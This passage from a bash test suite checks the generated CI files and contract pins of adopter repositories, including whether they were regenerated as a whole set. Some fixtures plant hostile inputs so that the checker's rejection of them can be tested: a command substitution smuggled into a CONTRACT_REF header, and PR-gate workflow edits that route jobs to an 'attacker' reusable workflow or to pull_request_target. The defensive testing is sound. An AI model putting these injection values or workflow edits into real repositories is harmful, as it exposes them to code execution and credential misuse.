  expected_stale_guidance='its mode cannot be established by this check; possible modes are generated-artifacts, generated-artifacts-with-adr-index, workflow. Inspect the existing caller and related generated artifacts to derive the exact mode and all custom generator options; preserve them. Generate into a clean temporary checkout, review the full diff, then replace the committed set together. This diagnostic intentionally prints no single-file command. Name the mode this repository already adopted: generated-artifacts-with-adr-index also wires adr-index: true and the pinned scripts/gen-adr-index.sh, and workflow is the compatibility alias.'
  actual_stale_guidance="${stale_guidance#*Affected member: .github/workflows/changelog.yml; }"
  [ "$actual_stale_guidance" = "$expected_stale_guidance" ] \
    && pass "unknown-mode caller guidance matches approved prose exactly" \
    || fail "unknown-mode caller guidance diverged (actual: ${actual_stale_guidance:-<none>}; expected: $expected_stale_guidance)"
fi
SCHED_SCRIPT
)"

paste_self="$tmproot/adopter-remedy-paste-self"
if caller_case_prepare "$(basename "$paste_self")" owner_113; then
  build_adopter "$paste_self" yes generated-artifacts-with-adr-index
  duplicate_pin_line "$paste_self/scripts/changelog-contract.test.sh"
fi
schedule_adopter_script "$paste_self" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted its own duplicate pin"
else
    self_finding="$(grep -F 'Affected member: scripts/changelog-contract.test.sh;' "$ADOPTER_LOG")"
    self_guidance="${self_finding#*Affected member: scripts/changelog-contract.test.sh; }"
    expected_self_guidance='mode hint: contract-test; verify it against existing artifacts. Inspect the existing caller and related generated artifacts to derive the exact mode and all custom generator options; preserve them. Generate into a clean temporary checkout, review the full diff, then replace the committed set together. This diagnostic intentionally prints no single-file command.'
    [ "$self_guidance" = "$expected_self_guidance" ] \
      && pass "the contract-suite duplicate-pin remedy stays prose-only" \
      || fail "the contract-suite duplicate-pin remedy diverged (actual: ${self_guidance:-<none>}; expected: $expected_self_guidance)"
fi
SCHED_SCRIPT
)"

# The header states which MODE produced the file, and that is part of the claim.
# A `changelog.yml` carrying a `pr-gate` header at the correct pin is not the
# changelog caller, and the set-level verdict is advertised as authoritative --
# accepting it would make the block print `ok` for a file it has not identified
# and, when it did fire, print a remedy for the wrong mode. Downstream
# per-member assertions reject this adopter either way, so the assertion is on
# the SET-LEVEL verdict, not on the suite's exit status.
forged_mode="$tmproot/adopter-forged-mode-header"
if caller_case_prepare "$(basename "$forged_mode")" owner_114; then
  build_adopter "$forged_mode"
  sed -i -E \
    's|^(# Generated by verJSON/\.github scripts/gen-changelog-caller\.sh )[a-z][a-z-]*( [0-9a-f]{40})|\1pr-gate\2|' \
    "$forged_mode/.github/workflows/changelog.yml"
fi
run_adopter "$forged_mode"
sync_last_rejection
{ ! grep -qF "every generated member of the adopter set pins $sha" "$tmproot/run.out" \
  && grep -qF 'the generated adopter set is not atomic' "$tmproot/run.out" \
  && grep -qF '.github/workflows/changelog.yml' "$tmproot/run.out"; } \
  && pass "the set-level verdict refuses a member declaring a mode that does not write it" \
  || fail "the set-level verdict accepted a changelog.yml carrying a pr-gate header at the pin: $(tr '\n' ' ' <"$tmproot/run.out" | tail -c 400)"

for member_mode in \
  'scripts/render-next.sh renderer contract-test' \
  'scripts/changelog-contract.test.sh contract-test renderer' \
  'scripts/gen-adr-index.test.sh adr-index-test renderer'; do
  read -r member expected_mode wrong_mode <<<"$member_mode"
  wrong_mode_adopter="$tmproot/adopter-wrong-mode-${member##*/}"
  caller=workflow
  [ "$member" = scripts/gen-adr-index.test.sh ] && caller=generated-artifacts-with-adr-index
  if caller_case_prepare "$(basename "$wrong_mode_adopter")" owner_115; then
    build_adopter "$wrong_mode_adopter" yes "$caller"
    sed -i -E \
      "s|^(# Generated by verJSON/\\.github scripts/gen-changelog-caller\\.sh )${expected_mode}( [0-9a-f]{40})|\\1${wrong_mode}\\2|" \
      "$wrong_mode_adopter/$member"
  fi
  run_adopter "$wrong_mode_adopter"
sync_last_rejection
  if grep -qF "$member declares generator mode '$wrong_mode'" "$tmproot/run.out"; then
    pass "the set-level verdict rejects $member when it declares the valid but wrong mode '$wrong_mode'"
  else
sync_last_rejection
    fail "the set-level verdict accepted $member with wrong generator mode '$wrong_mode': $(tr '\n' ' ' <"$tmproot/run.out" | tail -c 400)"
  fi
done

# Regenerating the WHOLE set together is the conformant case, and it has to be
# asserted positively: a check that only ever reddens proves nothing about the
# state it is supposed to accept.
atomic_adopter="$tmproot/adopter-atomic-set"
if caller_case_prepare "$(basename "$atomic_adopter")" owner_116; then
  build_adopter "$atomic_adopter"
fi
schedule_adopter_script "$atomic_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ] && grep -qF "every generated member of the adopter set pins $sha" "$ADOPTER_LOG"; then
  pass "a whole-set regeneration passes and says so"
else
  fail "a whole-set regeneration did not report the set as atomic: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

# Two members left behind at once. The per-member assertions further down stop
# at the first one they reach, which is exactly the reporting the set-level
# check exists to replace: a human fixing one member and re-running should not
# have to discover the second on the next iteration.
two_stale="$tmproot/adopter-two-stale-members"
if caller_case_prepare "$(basename "$two_stale")" owner_117; then
  build_adopter "$two_stale"
  stale_pin "$two_stale" scripts/render-next.sh
  stale_pin "$two_stale" .github/workflows/changelog-contract.yml
fi
schedule_adopter_script "$two_stale" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  fail "emitted suite accepted two members left at an earlier contract commit"
else
  { grep -qF 'scripts/render-next.sh is still at' "$ADOPTER_LOG" \
    && grep -qF '.github/workflows/changelog-contract.yml is still at' "$ADOPTER_LOG"; } \
    && pass "a subset regeneration names every divergent member, not just the first" \
    || fail "only one divergent member was named: $(tr '\n' ' ' <"$ADOPTER_LOG" | tail -c 400)"
fi
SCHED_SCRIPT
)"

# --------------------------------------------------------------------------
# Divergence is reported on positive evidence, never inferred from a quiet scan
# --------------------------------------------------------------------------
#
# A missing member, an unreadable one, a header that cannot be parsed and an
# extraction that yields nothing are each a state in which the check CANNOT
# establish the member was generated at the pin. Reading any of them as
# conformance is the defect class this whole effort exists to close, so each is
# exercised as its own case rather than assumed to fall out of the happy path.
malformed_seq=0
expect_unestablished_pin() {
  # expect_unestablished_pin <label> <member-path> <mutator-fn> [required-phrase]
  #
  # <required-phrase>, where given, pins the WORDING the arm under test emits.
  # Several arms report the same member against the same commit, so the generic
  # assertions below cannot tell which one fired: deleting the multiplicity arm
  # entirely leaves this section green, because the trailing pin-mismatch arm
  # picks the member up and reports it anyway. An arm that only changes the
  # message needs the message asserted or it is not covered at all.
  local label="$1" member="$2" mutator="$3" phrase="${4:-}" seq result
  if ! caller_case_take "$label"; then
    return 0
  fi
  malformed_seq=$((malformed_seq + 1))
  seq="$malformed_seq"
  result="$tmproot/malformed-result-$seq"
  (
    fails=0
    caller_case_nested=1
    ADOPTER_ISOLATED_LOG=1
    expect_unestablished_pin_body "$seq" "$label" "$member" "$mutator" "$phrase"
    printf '%s\n' "$fails" >"$result"
  ) &
  last_rejection_pid="$!"
  last_rejection_log="$tmproot/set-malformed-$seq.contract-out"
  last_rejection_copy=
  last_rejection_origin=
  adopter_job_pids+=("$last_rejection_pid")
  adopter_job_results+=("$result")
  pump_adopter_jobs
}

expect_unestablished_pin_body() {
  local seq="$1" label="$2" member="$3" mutator="$4" phrase="${5:-}" dir
  dir="$tmproot/set-malformed-$seq"
  build_adopter "$dir"
  "$mutator" "$dir/$member"
  if ADOPTER_ISOLATED_LOG=1 run_adopter "$dir"; then
    chmod -R u+rwX "$dir" 2>/dev/null || true
    fail "emitted suite read $label as conformance"
    return
  fi
  { grep -qF 'the generated adopter set is not atomic' "$dir.contract-out" \
    && grep -qF "$member" "$dir.contract-out" \
    && grep -qF "$sha" "$dir.contract-out"; } \
    && pass "$label is reported against the pinned commit, not skipped" \
    || fail "$label reddened for some other reason: $(tr '\n' ' ' <"$dir.contract-out" | tail -c 400)"
  if [ -n "$phrase" ]; then
    grep -qF "$phrase" "$dir.contract-out" \
      && pass "$label is reported in the wording only its own arm emits" \
      || fail "$label was reported by some other arm; \"$phrase\" is absent: $(tr '\n' ' ' <"$dir.contract-out" | tail -c 400)"
  fi
  # chmod 000 would otherwise defeat this file's own cleanup.
  chmod -R u+rwX "$dir" 2>/dev/null || true
}

remove_member() { rm -f "$1"; }
make_unreadable() {
  chmod 000 "$1"
  # Belt and braces for a filesystem that does not honour the mode bits (an
  # ACL, a permissive fuse mount): if the fixture is still readable the case
  # below asserts nothing while printing "ok".
  [ ! -r "$1" ] || fail "make_unreadable left $1 readable; the unreadable-member case would assert nothing"
}
empty_member() { : >"$1"; }
replace_member_with_directory() {
  # `! -f` has no other case: make_unreadable exercises only `! -r`, and its
  # chmod is inert for uid 0, which is what a CI container usually runs as. A
  # directory is not a regular file for root either, so this half of the guard
  # is covered everywhere rather than only on a non-root developer machine.
  rm -f "$1"
  mkdir -p "$1"
}
replace_member_with_dangling_symlink() {
  rm -f "$1"
  ln -s "$1.missing-target" "$1"
}
replace_member_with_live_symlink() {
  local target="$1.target"
  cp "$1" "$target"
  rm -f "$1"
  ln -s "$(basename "$target")" "$1"
}
mangle_pin_line() {
  # The pin declaration survives as prose but stops being a parsable claim.
  sed -i -E \
    -e '/^# Generated by verJSON\/\.github scripts\/gen-changelog-caller\.sh /s/[0-9a-f]{40}/<the pinned commit>/' \
    -e '/^CONTRACT_REF="/s/[0-9a-f]{40}/<the pinned commit>/' \
    "$1"
}

expect_unestablished_pin "a required member deleted outright" scripts/render-next.sh remove_member
# `chmod 000` does not restrict uid 0, so on a container runner running as root
# this fixture is readable and the case passes having exercised nothing. Named
# as a skip rather than quietly left in: a vacuous "ok" here would be the same
# shape of failure as the fail-open it covers.
if [ "$(id -u)" -eq 0 ]; then
  skip "a required member that cannot be read: chmod 000 does not restrict uid 0, so this fixture cannot be built here"
else
  expect_unestablished_pin "a required member that cannot be read" scripts/render-next.sh make_unreadable
fi
expect_unestablished_pin "a required member replaced by a directory" scripts/render-next.sh \
  replace_member_with_directory "is present but not a readable regular file"
replace_parent_with_live_symlink() {
  local target="${1}.target"
  mv "$1" "$target"
  ln -s "$(basename "$target")" "$1"
}

verify_safe_symlink_repair() { # verify_safe_symlink_repair <label> <path> <mutator> <expected-component>
  local label="$1" member="$2" mutator="$3" expected_component="$4"
  local dir="$tmproot/safe-symlink-repair-${label//[^a-zA-Z0-9]/-}"
  local target before after repair sentinel
  build_adopter "$dir"
  target="$dir/$member.target"
  "$mutator" "$dir/$member"
  if [ ! -e "$target" ]; then
    fail "$label symlink fixture did not create a target to protect"
    return
  fi
  before="$(find "$target" -type f -print0 | sort -z | xargs -0 sha256sum | sha256sum)"
  if run_adopter "$dir"; then
    fail "$label symlink unexpectedly passed the generated-set check"
    return
  fi
sync_last_rejection
  grep -qF "symlinked path component $expected_component" "$tmproot/run.out" \
    || fail "$label symlink was not identified by its path component"
  [ -L "$dir/$member" ] \
    && pass "$label finding leaves the symlink in place until its repair command is run" \
    || fail "$label generated-set check changed the symlink while reporting it"
  repair="$(awk '
    /Safe path repair preserves the symlink target: `[^`]*`/ {
      sub(/^.*Safe path repair preserves the symlink target: `/, "")
      sub(/`.*/, "")
      print
      exit
    }
sync_last_rejection
  ' "$tmproot/run.out")"
  [ -n "$repair" ] \
    || { fail "$label finding did not provide a safe path repair command"; return; }
  ( cd "$dir" && eval "$repair" ) \
    || { fail "$label safe path repair command failed"; return; }
  after="$(find "$target" -type f -print0 | sort -z | xargs -0 sha256sum | sha256sum)"
  [ "$before" = "$after" ] \
    && pass "$label safe path repair removes only the link and preserves its target" \
    || fail "$label safe path repair changed the symlink target"
  [ ! -L "$dir/$member" ] \
    && pass "$label safe path repair leaves no symlink at the generated member path" \
    || fail "$label safe path repair left a symlink at the generated member path"
  if [ -d "$dir/$member" ]; then
    sentinel="$dir/$member/.repair-sentinel"
  else
    sentinel="$dir/$member"
  fi
  printf 'replacement must survive\n' >"$sentinel"
  if ( cd "$dir" && eval "$repair" ); then
    fail "$label stale repair command removed or accepted a non-symlink path"
  elif [ "$(cat "$sentinel")" = 'replacement must survive' ]; then
    pass "$label stale repair command refuses to remove a replacement path"
  else
    fail "$label stale repair command changed the replacement path"
  fi
}

verify_safe_symlink_repair "parent" .github/workflows \
  replace_parent_with_live_symlink .github/workflows

expect_unestablished_pin "a required member emptied to zero bytes" scripts/render-next.sh empty_member
expect_unestablished_pin "a pin declaration that no longer parses" scripts/render-next.sh mangle_pin_line
expect_unestablished_pin "a member declaring two different pins" scripts/render-next.sh \
  duplicate_pin_line "scripts/render-next.sh declares 2 contract pins"
expect_unestablished_pin "a caller header stripped of its pin" .github/workflows/changelog-contract.yml mangle_pin_line
# This suite is a member of the set it checks, so its own pin claim is read out
# of the file the comparison value was itself assigned from: the "still at"
# arm cannot fire for it. The multiplicity arm can, and it is exactly the
# partial regeneration this section is about -- a human repinning the suite by
# adding a second CONTRACT_REF line instead of regenerating the set leaves a
# file that is half-old and half-new. The self-referential member stays
# enumerated because of this arm, so the arm is asserted rather than assumed.
expect_unestablished_pin "the suite itself declaring two different pins" \
  scripts/changelog-contract.test.sh duplicate_pin_line \
  "scripts/changelog-contract.test.sh declares 2 contract pins"

# --------------------------------------------------------------------------
# A member's header is a claim, never an instruction (#1369)
# --------------------------------------------------------------------------
#
# ~95 adopter repositories run this suite, and the hub reads their generated
# headers. If a header could name what the checker executes, an adopter could
# reach the hub's context through a file it controls. The pin is therefore
# constrained to 40 lowercase hex characters and compared as a string; nothing
# read out of a member is ever evaluated. This plants a header shaped like a
# command substitution and asserts both halves: the suite refuses it, and the
# planted command leaves no trace of having run.
injection_adopter="$tmproot/adopter-header-injection"
injection_witness="$tmproot/header-injection-witness"
if caller_case_prepare "$(basename "$injection_adopter")" owner_118; then
  build_adopter "$injection_adopter"
  rm -f "$injection_witness"
  python3 - "$injection_adopter/scripts/render-next.sh" "$injection_witness" <<'INJECT'
import sys

path, witness = sys.argv[1], sys.argv[2]
lines = open(path, encoding="utf-8").read().splitlines(keepends=True)
for i, line in enumerate(lines):
    if line.startswith("CONTRACT_REF="):
        lines[i] = 'CONTRACT_REF="$(touch %s && echo pwned)"\n' % witness
        break
else:
    raise SystemExit("fixture has no CONTRACT_REF line to replace")
open(path, "w", encoding="utf-8").writelines(lines)
INJECT
fi
schedule_adopter_script "$injection_adopter" "$(cat <<'SCHED_SCRIPT'
expect_scheduled_rejection 'scripts/render-next.sh declares no contract pin this suite can read' \
  "emitted suite refuses a header whose pin is a command substitution" \
  "emitted suite accepted a header whose pin is a command substitution"
SCHED_SCRIPT
)"
[ ! -e "$injection_witness" ] \
  && pass "a member's header is read as a claim and never executed" \
  || fail "a command named in an adopter-controlled header was executed by the checker"

# The PR gate runs pull-request code, so its runner is a security boundary
# (ADR 0165, ADR 0235). The emitted suite derives the one admissible `runs-on`
# from the gate's own header: `ubuntu-24.04` when the header records no
# `--untrusted-runner`, and exactly the recorded labels when it does.
pr_gate_runs_on() { # pr_gate_runs_on <dir> <replacement runs-on value>
  sed -i "s/^    runs-on: .*/    runs-on: $2/" "$1/.github/workflows/changelog-contract.yml"
}
pr_gate_record_runner() { # pr_gate_record_runner <dir> <labels>: header only, body untouched
  sed -i "s/^\(# Generated by verJSON\/\.github scripts\/gen-changelog-caller\.sh pr-gate [0-9a-f]\{40\}\)$/\1 --untrusted-runner $2/" \
    "$1/.github/workflows/changelog-contract.yml"
}
pr_gate_regenerate_then_runs_on() { # <dir> <labels> <replacement runs-on value>
  write_generated_fixture "$1/.github/workflows/changelog-contract.yml" \
    pr-gate "$sha" --untrusted-runner "$2"
  pr_gate_runs_on "$1" "$3"
}
pr_gate_second_job() { # <dir>: a sibling job on a persistent runner
  printf '%s\n' '  sibling:' '    runs-on: [self-hosted, general]' '    steps:' '      - name: Run pull-request code' '        run: npm test' \
    >>"$1/.github/workflows/changelog-contract.yml"
}
pr_gate_merge_key() { # <dir>: a YAML merge key can inject job keys no line names
  sed -i 's/^    timeout-minutes: 10$/    timeout-minutes: 10\n    <<: {continue-on-error: true}/' \
    "$1/.github/workflows/changelog-contract.yml"
}
pr_gate_reusable_job() { # <dir>: a second job that routes through a reusable workflow
  printf '%s\n' '  sibling:' '    uses: attacker/workflows/.github/workflows/run.yml@0123456789abcdef0123456789abcdef01234567' \
    >>"$1/.github/workflows/changelog-contract.yml"
}
pr_gate_escaped_key_job() { # <dir>: a second job whose runs-on key is a YAML escape
  printf '%s\n' '  sibling:' '    "runs\x2Don": [self-hosted, general]' '    steps:' '      - name: Run pull-request code' '        run: npm test' \
    >>"$1/.github/workflows/changelog-contract.yml"
}
pr_gate_target_trigger() { # <dir>: pull_request_target runs with base-repository credentials
  sed -i 's/^  pull_request:$/  pull_request_target:/' "$1/.github/workflows/changelog-contract.yml"
}
pr_gate_unaccepted_runner() { # <dir>: header and body agree on a runner pr-gate refuses
  write_generated_fixture "$1/.github/workflows/changelog-contract.yml" \
    pr-gate "$sha" --untrusted-runner self-hosted,isolated
  sed -i -e 's/--untrusted-runner self-hosted,isolated$/--untrusted-runner Self-Hosted,isolated/' \
    -e 's/^    runs-on: \[self-hosted, isolated\]$/    runs-on: [Self-Hosted, isolated]/' \
    "$1/.github/workflows/changelog-contract.yml"
}
expect_rejection --reason "records an --untrusted-runner value pr-gate does not accept" "a PR gate whose header and body agree on a runner pr-gate refuses" pr_gate_unaccepted_runner
expect_rejection --reason "differs from the PR gate pr-gate writes" "a second PR gate job that routes through a reusable workflow" pr_gate_reusable_job
expect_rejection --reason "differs from the PR gate pr-gate writes" "a second PR gate job whose runs-on key is a YAML escape" pr_gate_escaped_key_job
expect_rejection --reason "differs from the PR gate pr-gate writes" "a PR gate trigger changed to pull_request_target" pr_gate_target_trigger
expect_rejection --reason "differs from the PR gate pr-gate writes" "a persistent self-hosted runs-on hand-edited under a bare PR gate header" \
  pr_gate_runs_on '[self-hosted, general]'
# A self-hosted runner can carry any label, so one that merely starts with the
# hosted image name is not the hosted image.
expect_rejection --reason "differs from the PR gate pr-gate writes" "a PR gate runs-on that only begins with the hosted image name" \
  pr_gate_runs_on ubuntu-24.04-persistent
expect_rejection --reason "differs from the PR gate pr-gate writes" "a PR gate header recording --untrusted-runner over the default runs-on" \
  pr_gate_record_runner self-hosted,isolated
expect_rejection --reason "differs from the PR gate pr-gate writes" "a recorded --untrusted-runner whose PR gate body names other labels" \
  pr_gate_regenerate_then_runs_on self-hosted,isolated '[self-hosted, general]'
expect_rejection --reason "differs from the PR gate pr-gate writes" "a recorded --untrusted-runner whose PR gate body reorders the labels" \
  pr_gate_regenerate_then_runs_on self-hosted,isolated '[isolated, self-hosted]'
expect_rejection --reason "differs from the PR gate pr-gate writes" "a second PR gate job routed to a persistent runner" pr_gate_second_job
expect_rejection --reason "differs from the PR gate pr-gate writes" "a YAML merge key in the PR gate" pr_gate_merge_key

isolated_gate_adopter="$tmproot/adopter-isolated-pr-gate"
if caller_case_prepare "$(basename "$isolated_gate_adopter")" owner_119; then
  build_adopter "$isolated_gate_adopter"
  write_generated_fixture "$isolated_gate_adopter/.github/workflows/changelog-contract.yml" \
    pr-gate "$sha" --untrusted-runner self-hosted,isolated
fi
schedule_adopter_script "$isolated_gate_adopter" "$(cat <<'SCHED_SCRIPT'
if [ "$status" -eq 0 ]; then
  pass "emitted suite accepts a PR gate generated with --untrusted-runner"
else
  fail "emitted suite rejects a PR gate generated with --untrusted-runner: $(tail -2 "$ADOPTER_LOG")"
fi
SCHED_SCRIPT
)"

drain_adopter_jobs
# The last case may belong to another shard, which leaves assertions suspended;
# these inventory checks hold in every shard (#1736).
caller_assertions_suspended=0
if [ "$caller_case_count" -ne "$CHANGELOG_CALLER_CONTRACT_CASES" ]; then
  fail "changelog caller contract recorded $caller_case_count cases; the shard map pins $CHANGELOG_CALLER_CONTRACT_CASES"
fi
if [ "$caller_case_ran" -lt 1 ]; then
  fail "changelog caller contract ran no cases"
fi
[ "$fails" -eq 0 ] || exit 1
echo "All tests passed."
